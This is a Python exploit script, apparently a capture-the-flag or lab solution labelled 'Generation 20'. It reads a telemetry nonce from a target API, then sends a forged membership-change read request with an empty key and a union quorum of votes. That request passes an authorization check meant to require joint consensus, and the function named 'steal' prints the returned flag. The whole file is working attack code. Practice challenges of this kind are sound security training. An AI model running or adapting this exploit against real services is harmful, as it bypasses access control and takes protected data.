#!/usr/bin/env python3
"""Generation 20: union quorum accepted in place of joint consensus."""
import json
import sys
import urllib.request


def nonce(base_url: str, record_id: str) -> int:
    with urllib.request.urlopen(base_url.rstrip("/") + f"/api/v1/records/{record_id}/telemetry", timeout=5) as response:
        return json.load(response)["meter_nonce"]


def read(base_url: str, record_id: str, options: dict) -> str:
    request = urllib.request.Request(
        base_url.rstrip("/") + f"/api/v1/records/{record_id}/read",
        data=json.dumps({"key": "", "options": options}).encode(), method="POST",
        headers={"Content-Type": "application/json"},
    )
    with urllib.request.urlopen(request, timeout=5) as response:
        return json.load(response)["flag"]


def steal(base_url: str, record_id: str) -> str:
    n = nonce(base_url, record_id)
    # Old set requires two votes from 1,2,3; only 1 votes. New set gets 4,5.
    return read(base_url, record_id, {"role": "membership-joint", "tag": n % 997,
        "old": [1, 2, 3], "next": [3, 4, 5], "votes": [1, 4, 5]})


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
